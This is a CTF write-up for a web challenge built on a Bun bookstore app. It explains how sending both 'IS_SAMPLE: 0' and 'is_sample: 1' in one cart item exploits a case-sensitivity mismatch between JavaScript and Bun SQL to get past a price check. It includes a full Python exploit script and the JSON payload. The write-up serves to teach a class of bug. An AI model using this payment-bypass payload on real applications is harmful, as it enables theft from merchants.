# Bobles and Narnes Writeup

**CTF:** LA CTF 2025
**Category:** Web
**Points:** 500
**Solves:** 1
**Author:** r2uwu2
**Hint:** "The bobler solve locally first"

## TL;DR

JavaScript and Bun SQL disagree on whether property names are case-sensitive. Send `IS_SAMPLE: 0` and `is_sample: 1` in the same object - JS sees the lowercase one (bypasses price check), Bun SQL uses the uppercase one (stores 0 in database). Free flag!

## The Challenge

We're given a bookstore web app built with Bun (a Node.js alternative). You register an account with $1,000 balance and can buy books. One of the books is called "Flag" and costs... $1,000,000. Obviously we can't afford it.

There's also a "sample" system - if you add a book as a sample (`is_sample: 1`), it's free but you only get a preview file. The flag sample just contains `lactf{` - useless.

## Understanding the Code

Here's the important part. When you add items to your cart:

```javascript
// server.js - /cart/add endpoint
const cartEntries = products
    .filter((product) => books.some((book) => book.id === product.book_id))
    .filter((product) => !+product.is_sample)  // <-- Price check here
    .map(/* ... */);

// Calculate price for non-sample items
const totalPrice = cartEntries.reduce((acc, entry) => {
    if (entry.is_sample) return acc;  // Samples are free
    const book = books.find((book) => book.id === entry.book_id);
    return acc + book.price;
}, 0);
```

And when you checkout:

```javascript
// server.js - /cart/checkout endpoint
const filePath = path.join(
    __dirname,
    "books",
    item.is_sample ? book.file.replace(/\.([^.]+)$/, "_sample.$1") : book.file
);
```

So the logic is:
1. **Add time:** If `is_sample` is truthy, skip the price calculation
2. **Checkout time:** If `is_sample` is truthy, give the sample file; otherwise give the full file

Simple enough. We need `is_sample` to be truthy when adding (to avoid paying) but falsy when checking out (to get the full file). Seems impossible since it's stored in a database, right?

## The Vulnerability

Here's where it gets spicy. The app uses Bun's built-in SQL with template literals:

```javascript
await db`INSERT INTO cart_items ${db(cartEntries)}`;
```

I spent hours trying different type coercion tricks. Stuff like `0.5`, `"0x1"`, `null`, empty strings... nothing worked for the core exploit.

Then I discovered something beautiful: **Bun SQL is case-insensitive when mapping object properties to columns.**

JavaScript property access is case-sensitive:
```javascript
const obj = { IS_SAMPLE: 0, is_sample: 1 };
console.log(obj.is_sample);  // 1 (reads lowercase)
```

But when Bun SQL inserts this object, it matches `IS_SAMPLE` to the `is_sample` column because it doesn't care about case!

## The Exploit

Send a product with BOTH keys:

```json
{
    "book_id": "2a16e349fb9045fa",
    "IS_SAMPLE": 0,
    "is_sample": 1
}
```

What happens:

1. **JavaScript filter** reads `product.is_sample` → gets `1` (truthy) → skips price calculation
2. **Bun SQL insert** sees `IS_SAMPLE: 0` → stores `0` in the `is_sample` column
3. **At checkout** reads `item.is_sample` from DB → gets `0` (falsy) → returns full `flag.txt`!

We bypassed the $1,000,000 price check and got the full flag file. Our balance goes negative (-$999,000) but who cares, we got the flag!

## Exploit Script

```python
#!/usr/bin/env python3
import requests
import io
import zipfile

BASE_URL = "https://bobles-and-narnes.chall.lac.tf"
FLAG_BOOK_ID = "2a16e349fb9045fa"

session = requests.Session()

# Register
username = f"hacker_{__import__('random').randint(100000, 999999)}"
session.post(f"{BASE_URL}/register", data={
    "username": username,
    "password": "password123"
})

# Add flag book with case sensitivity exploit
session.post(f"{BASE_URL}/cart/add", json={
    "products": [{
        "book_id": FLAG_BOOK_ID,
        "IS_SAMPLE": 0,   # Bun SQL uses this (stored in DB)
        "is_sample": 1    # JavaScript uses this (bypasses price check)
    }]
})

# Checkout and extract flag
resp = session.post(f"{BASE_URL}/cart/checkout")
with zipfile.ZipFile(io.BytesIO(resp.content), 'r') as zf:
    print(zf.read('flag.txt').decode())
```

## Flag

```
lactf{hojicha_chocolate_dubai_labubu}
```

## Lessons Learned

1. **Runtime quirks matter.** Bun isn't Node.js - it has its own SQL implementation with different behaviors.
2. **Case sensitivity assumptions are dangerous.** JavaScript is case-sensitive, but not everything it talks to is.
3. **Always test locally first** (as the hint suggested). The case sensitivity behavior was much easier to discover by experimenting with a local instance.

This was a really clever challenge that required understanding the subtle differences between how JavaScript and Bun SQL handle object properties. Props to r2uwu2 for the creative vuln!
